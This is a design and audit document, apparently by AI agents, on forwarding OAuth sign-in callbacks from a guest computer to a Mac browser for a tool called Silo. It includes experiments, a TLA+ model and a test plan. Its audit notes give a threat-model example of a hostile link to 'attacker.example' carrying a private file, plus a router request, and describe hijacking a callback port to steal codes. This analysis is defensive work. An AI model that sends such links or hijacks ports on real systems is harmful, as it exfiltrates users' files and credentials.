# A sign-in started in a computer

## The choice

An agent's part, 22 November 2026. In main, Claude Code connects to Linear's MCP server, which asks
you to sign in. With your yes, the page opens in the browser on your Mac, where you are already
signed in to Linear. You approve, and the answer reaches Claude Code in main.

The options:

- Build it (recommended). A sign-in started in any computer finishes in your own browser. It costs a
  yes each time, and a new way for a computer to reach your Mac: it can open a page in your browser.
  The code the provider sends back passes through Silo and stays out of the record. How Silo learns
  the link, and where the answer has to go, is still to find out.
- Leave it out. You copy the link into your browser yourself. A sign-in that offers a code to paste,
  as Claude Code's own does, still works. It costs every sign-in that waits for its answer on the
  computer itself, as many MCP sign-ins do: it never gets it. On a macOS computer you can sign in
  again in its own browser instead.

Recommended: build it. polarzero called it super important, and without it such a sign-in cannot finish at
all in a computer with no screen.

## polarzero's words (21 November 2026)

> That thing about signin callback to do from the user machine is super important. I think it's
> related to giving ports from a computer accessible on the machine, which I believe is already
> planned. This is an important feature indeed.

polarzero marks this feature as important.

## The need

An agent program or an MCP server starts a sign-in by printing or opening a link. It then waits on a
port of its own localhost for the provider's answer. The link has to open in the browser where you
are signed in, which is on your Mac. The provider then sends that browser to localhost. That is the
Mac and not the computer, so the program never gets its answer. This breaks whenever the program and
the browser are on different machines.

## An agent's notes

- Two things cross. The link goes out, from the computer to the browser on your Mac. One request
  comes in, from the Mac to a port of the computer.
- The program often picks the port at random for each sign-in, so a grant set in advance does not
  fit. Opening a port is granting, so Silo asks you. How Silo learns the link and the port is to
  find out.
- Opening a link on your Mac is not one of the channels of `channel-list`. Whether it is a channel
  of its own is to settle there.
- The sign-in stays the vendor's own flow, as `logins` proposes, and nothing
  is disguised (`disguising`). The provider's answer carries a code that works as a login for a
  short time. It passes through and stays out of the record, as the value of a secret does. How is
  to design.
- polarzero said on 18 November 2026, in `logins`, that how a login gets into a computer is not for
  Silo to solve. This entry holds no login and moves none. It lets the vendor's flow finish across
  two machines.
- A macOS computer has a browser of its own, where a sign-in can finish with nothing crossing. You
  then sign in to the provider again inside the computer. A Linux computer with no desktop has no
  browser.
- Bad paths to design: you say no. No answer comes from the provider. The program gave up waiting
  before the answer arrived. Two sign-ins wait on the same port number in two computers.

## How Silo learns the link and the port (24 November 2026)

An agent's part, 24 November 2026. Tried on Linux with a fake MCP server that signs in with OAuth
(dynamic registration, a code with PKCE, then tokens), and `mcp login` in Claude Code 2.1.331 and
Codex 0.172.0. `BROWSER` pointed at a small script standing in for Silo: it logged the link it was
given, followed the server's redirect, and called the address it was sent to, as your browser
would after your yes.

- **Both open the link through `BROWSER`.** Each ran the script with the link as its one argument.
  So a command of Silo's in the computer, named by `BROWSER` in its environment, learns every link
  a program opens, with no change to the program. `xdg-open` reads the same variable.
- **The port is in the link.** Each link carried `redirect_uri=http://localhost:50946/callback`
  (Claude Code) or `http://127.0.0.1:37285/callback/<id>` (Codex), a new port each time. Silo reads
  it there before it opens anything.
- **Both finished.** The script's call to that address got a 200, and each program saved its
  tokens: "Authenticated with "fake"" and "Successfully logged in to MCP server 'fake'".
- **Claude Code also takes the answer pasted.** In a terminal it shows "Or paste the redirect URL
  here", so the answer can reach it as text. Without a terminal it refuses: "this isn't an
  interactive terminal". Codex has `--no-browser`, which prints the link and takes the answer the
  same way.

So the two crossings of the notes are known before they happen: Silo gets the link from its
`BROWSER` command, opens it on your Mac with your yes, and listens on the port named in the link,
on your Mac, only until that one answer comes, then passes it to the same port in the computer.
Two computers that pick the same port at once is the case left: Silo can refuse the second until
the first is done. The scripts are in the project files, `research/2026-11-24-mcp-oauth`.

## Audit notes (December 2026)

An agent's part, 2 December 2026. Two TLA+ trials of the link and its callback port, and probes on
polarzero's Mac, found what follows (`research/2026-12-01-boundary-secrets-links-tla-and-audit`,
`research/2026-12-01-boundary-oauth-tla-counter-audit`,
`research/2026-12-01-macos-security-and-apfs-live-probes`,
`research/2026-12-01-sys-simsys-driver-wave4-audit`, `research/2026-12-01-plan-and-threat-model-audit`).

**The listener on your Mac.**

- For a `localhost` redirect, the helper binds both `127.0.0.1:P` and `[::1]:P`, with `IPV6_V6ONLY`
  set to 1 and `SO_REUSEADDR` set to 1, and never `SO_REUSEPORT`. If either bind fails, it releases
  the other and the open fails. A `127.0.0.1` or `[::1]` redirect binds that address only. Measured:
  with this, none of 40 attempts by another program received a callback. With `SO_REUSEPORT` on
  Silo's sockets, a later bind took 9 callbacks of 9. Without `SO_REUSEADDR`, binding the same port
  again right after a callback failed (`TIME_WAIT`). Case without the second address: another
  program binds `[::1]:P`, the browser tries `::1` first, and that program gets the code.
- A failed open ends the sign-in before the redirect reaches the browser. In the one run where
  Silo's open failed and the flow went on, the other program received every callback.
- A link is resolved only once its port is open. Until then a failed open is tried again until the
  link's time limit, and the browser is opened only on `opened`. Today an open that fails, even
  against your own `codex login`, ends the sign-in for good, and a resent open can then bind the
  port with no row in the engine.

**The one-shot port.** As built and as `mvp-api-v2` words it, the browser may reach the port before
Silo holds it, a favicon or a prefetch takes the one forward, and "then closes" hands the port, and
the browser's retry with the same code, to the next program that binds it. The port is opened first,
then the link in your browser. It forwards the one request to the `redirect_uri` path that carries
the link's `state`, never records its query, answers every other request without forwarding it, and
closes at its time limit or when the computer stops. Taking it is atomic: with the check and the
mark apart, the browser's callback and its retry both reach the computer (TLC, 10 states).

**The port is read from the link.** The engine reads the port from the link's `redirect_uri` and
refuses one that is not loopback or is under 1024. Today it takes `callback_port` from what the
computer says, and any port above 0 passes. A flood of links fills the driver's queue of 64
observations, so a `port_finished` can be refused and its port stays open in the state: an
observation that changes the state gets a place kept for it, one per port.

**A restore ends sign-ins** (`restore-to-a-checkpoint`'s audit notes).

**A rule for links** is still missing. A closed computer can ask to open
`http://192.168.1.1/apply.cgi?…`, or `https://attacker.example/cb?d=<1 KB of a private file>`, and
your yes makes your browser send it. The threat model proposes: a link is the eighth channel of
`channel-list`; only `https` to a public host; the ask shows the host and the decoded query, with
its length; a closed computer opens no link. polarzero's to rule.

## Protocol model

An agent's part, 2 December 2026, on polarzero's M4 Max (16 cores, 64 GB, macOS 26.5), with
`tools/tla/tlc -workers 4` (TLC 2.19, `tla2tools.jar` 1.7.4, OpenJDK 25.0.1 from Homebrew), deadlock
checking on, no `-deadlock`, `-simulate`, `-dfid` or `--allow-dead-actions` on the final run. The
spec is the counter-audit's `SiloSignInV2`: link L and its one-shot callback port P, the two
addresses `localhost` names, another program that binds one of them and may leave, another
computer's one-shot port on the same port, a restore of the running computer, and time that need not
pass. The only change: the six `\E` over a message set are named actions (`ERecv`, `LoseToE`,
`LoseToH`, `HRecvStop`, `HRecvRestore`, `HRecv`), so TLC's coverage names each one. The
configuration lists the 37 actions on `\* ACTIONS:` lines. No `.tla` or `.cfg` file is in the
repository.

- **The final run.** `SignInFinal.cfg`: two runs of the computer, one restore, one fault, every rule
  (`BindFirst`, `StopCloses`, `FinBare`, `PortTTL`, `BindOnce`, `Linger`, `Match`, `AtomicTake`,
  `BothFamilies`, `RestoreCloses`, `RetryBind`), eight invariants and three temporal properties
  (`LinkResolvesOnceDue`, `PortsEndOnceDue`, `SignInCompletesIfNoFault`): 40,492,471 states
  generated, 4,855,445 distinct, graph depth 44, no error, in 56 min 10 s. The same numbers as the
  counter-audit's run.
- **Zero dead actions.** Each of the 37 actions besides `Init` fired. `Rest` fires only into states
  already found.
- **Planted faults, each caught.**
  - `AtomicTake` off: `OneShotMeansAtMostOne` in 10 states. You approve; the helper binds P; your
    browser sends the callback and a retry of it; the listener accepts both before either takes the
    port, and both are forwarded into the computer.
  - Progress, a helper that fails every bind while no fault has happened (one run, no restore):
    `SignInCompletesIfNoFault` in 8 states, then a loop of resent opens that fail.

**Counterexamples found while designing.** None new: the spec passed as printed. Wave 2D's and the
counter-audit's counterexamples (L1 to L4) and the rule each led to stand.

| TLA+ | Kind | Zig check that will enforce it |
|---|---|---|
| `OneShotMeansAtMostOne` | safety | Listener unit test: two requests accepted together, one forward; `zig build sim`: `core/moves.zig`'s table, a port spent once; `zig build helper-sim`: law `ports_belong_to_the_guest_that_asked` across a stop and a restore |
| `OneShotTakesTheCallback` | safety | Listener unit test: a favicon, a probe, a wrong path or a wrong `state` gets 404 and takes nothing |
| `NoStaleListener`, `NoListenerAfterStop` | safety | `zig build sim`: `core/moves.zig`'s table, a stop or a restore resolves the computer's pending links and ends its one-shot ports; `core/invariants.zig`: no open port row for a stopped computer; `zig build helper-sim`: law `ports_belong_to_the_guest_that_asked` |
| `CodeOnlyToGuest` | safety | Mac kit test: a program binds `[::1]:P` before and after the approval; the open fails or the callback reaches the computer; `zig build helper-sim`: the helper binds every address of `localhost` or none |
| `CodeStaysInItsComputer` | safety | Listener unit test with a callback whose `state` is another link's |
| `NoCodeInRecord` | safety | `zig build loop-sim`: `port_finished` holds the port and nothing of the request; no byte of a query enters the record |
| `TypeOK` | safety | `core/invariants.zig` `checkState`, under `zig build sim` |
| `SignInCompletesIfNoFault` | liveness | `zig build helper-sim`: law `a_fault_free_sign_in_completes` in `sim/laws.zig`; planted fault: a helper that binds only after a fault |
| `LinkResolvesOnceDue`, `PortsEndOnceDue` | liveness | `zig build sim`: laws `links_resolve_once_their_time_passed` and `ports_end_once_their_time_passed` in `sim/laws.zig` |
| `ECrash`, `ERestart` | fault | `zig build loop-sim`: a crash at every call the runtime makes |
| `LoseToH`, `LoseToE`, `EResend`, `EResendStop`, `EResendRestore` | fault | `zig build helper-sim`: the transport between the world's engine and helper drops and repeats; `zig build loop-sim`: a full driver queue refuses an observation |
| `HStart`, `HExit`, `HRecv`, `HRecvStop`, `HRecvRestore`, `HFin`, `HUnbind` | helper | `zig build helper-sim`: actions of `sim/actions.zig` in the helper world |
| `BCallback`, `BExtra`, `LAccept`, `LFwd`, `LRefuse`, `LMiss`, `LNone` | browser, listener | Listener unit tests; `zig build helper-sim`: the browser's callback, its retry and a favicon as world actions |
| `OBind`, `OLeave`, `SibBind`, `SibFree` | environment | Mac kit tests with a program that binds one address of the port, and two computers on one port |
| `UApprove`, `UDeny`, `UStop`, `UStart`, `UDrop`, `URestore`, `EStopped`, `EPortExpire`, `EExpire`, `Tick` | input, time | `sim/gen.zig`'s random calls (`checkpoints.restore` of a running computer while a link is pending among them) and the simulated clock, under `zig build sim` |
